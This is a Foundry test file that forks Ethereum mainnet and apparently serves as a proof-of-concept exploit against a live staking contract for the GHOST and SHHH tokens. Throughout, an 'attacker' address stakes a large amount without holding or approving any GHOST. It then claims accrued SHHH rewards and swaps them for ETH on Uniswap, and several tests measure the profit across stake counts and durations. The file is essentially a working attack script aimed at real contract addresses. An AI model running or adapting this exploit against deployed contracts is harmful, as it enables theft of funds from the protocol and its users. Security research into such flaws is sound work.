// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function allowance(address,address) external view returns (uint256); }
interface IGhost is IERC20 {
    function transferFrom(address,address,uint256) external returns (bool);
    function allowedFragments(address,address) external view returns (uint256);
}
interface IRD {
    function stakeGhost(uint256) external;
    function claimGhostRewards(uint256) external;
    function claimAllGhostRewards() external;
    function ghostStakeCount(address) external view returns (uint32);
    function getTotalEarnedGhostRewards(address) external view returns (uint256);
    function getTotalCurrentStaked() external view returns (uint256);
}
interface IRouter { function swapExactTokensForETHSupportingFeeOnTransferTokens(uint,uint,address[] calldata,address,uint) external; }

contract SilentLiveTest is Test {
    address constant RD = 0xEc9d072e09641FB70Ac8B7B5Cda6217D0c517398;
    address constant GHOST = 0x15Acb6Cfff11FB49ac81c686A60fE2db3b6596AE;
    address constant SHHH = 0x3F9EBc26a5B327C2982Ec0A80C5BdAd589D59EF0;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant LIVE = 0x89b7554A6447846817cE1739A84cFCe352841330;
    address constant OLD_RD = 0x5FE657e51564ABb0083A30BB749C89DF8D60aC2f;
    uint256 constant PIN = 26702718;
    uint256 constant MAX = 272_000_000_000_000_000_000;
    IRD rd = IRD(RD);
    IGhost ghost = IGhost(GHOST);
    IERC20 shhh = IERC20(SHHH);

    function setUp() public { vm.createSelectFork("https://ethereum-rpc.publicnode.com", PIN); }

    function _sell(address attacker, uint256 amount) internal returns (uint256 ethOut) {
        vm.startPrank(attacker);
        shhh.approve(ROUTER, amount);
        address[] memory path = new address[](2); path[0]=SHHH; path[1]=WETH;
        uint256 b = attacker.balance;
        IRouter(ROUTER).swapExactTokensForETHSupportingFeeOnTransferTokens(amount, 0, path, attacker, block.timestamp);
        ethOut = attacker.balance - b;
        vm.stopPrank();
    }

    function test_live_state() public {
        assertEq(ghost.balanceOf(LIVE), 0);
        assertEq(ghost.allowedFragments(LIVE, RD), 0);
        assertEq(rd.ghostStakeCount(LIVE), 1);
        assertGt(rd.getTotalEarnedGhostRewards(LIVE), 160_000e18);
        assertEq(rd.getTotalCurrentStaked(), 272000000037906692000);
        emit log_named_uint("live_pending", rd.getTotalEarnedGhostRewards(LIVE));
    }

    function test_negative_no_stake_and_old_rd() public {
        address attacker = address(0xBEEF);
        assertEq(rd.ghostStakeCount(attacker), 0);
        vm.warp(block.timestamp + 1 days);
        assertEq(rd.getTotalEarnedGhostRewards(attacker), 0);
        vm.prank(attacker);
        vm.expectRevert();
        rd.claimGhostRewards(0);
        vm.prank(attacker);
        vm.expectRevert();
        IRD(OLD_RD).stakeGhost(MAX);
    }

    function test_single_stake_1day() public {
        address attacker = address(0xCAFE);
        vm.prank(attacker); uint256 g0 = gasleft(); rd.stakeGhost(MAX); emit log_named_uint("stake_gas", g0-gasleft());
        assertEq(ghost.balanceOf(attacker), 0);
        assertEq(ghost.allowedFragments(attacker, RD), 0);
        vm.warp(block.timestamp + 1 days);
        uint256 pending = rd.getTotalEarnedGhostRewards(attacker);
        emit log_named_uint("pending_1d_1stake", pending);
        vm.prank(attacker); uint256 g1=gasleft(); rd.claimGhostRewards(0); emit log_named_uint("claim_gas", g1-gasleft());
        uint256 claimed = shhh.balanceOf(attacker);
        assertApproxEqAbs(claimed, pending, 1);
        uint256 out = _sell(attacker, claimed);
        emit log_named_uint("eth_1d_1stake", out);
    }

    function _runMany(uint256 n, uint256 days_) internal {
        address attacker = address(0xA11CE);
        uint256 gtot;
        for (uint i=0;i<n;i++) { vm.prank(attacker); uint256 g=gasleft(); rd.stakeGhost(MAX); gtot += g-gasleft(); }
        emit log_named_uint("stakes_gas", gtot);
        assertEq(ghost.balanceOf(attacker), 0);
        assertEq(rd.ghostStakeCount(attacker), n);
        vm.warp(block.timestamp + days_*1 days);
        uint256 pending = rd.getTotalEarnedGhostRewards(attacker);
        emit log_named_uint("pending", pending);
        vm.prank(attacker); uint256 gc=gasleft(); rd.claimAllGhostRewards(); emit log_named_uint("claim_all_gas", gc-gasleft());
        uint256 claimed = shhh.balanceOf(attacker);
        emit log_named_uint("claimed", claimed);
        uint256 out = _sell(attacker, claimed);
        emit log_named_uint("eth_out", out);
    }

    function test_10stakes_7days() public { _runMany(10, 7); }
    function test_20stakes_7days() public { _runMany(20, 7); }
    function test_10stakes_1day() public { _runMany(10, 1); }
}
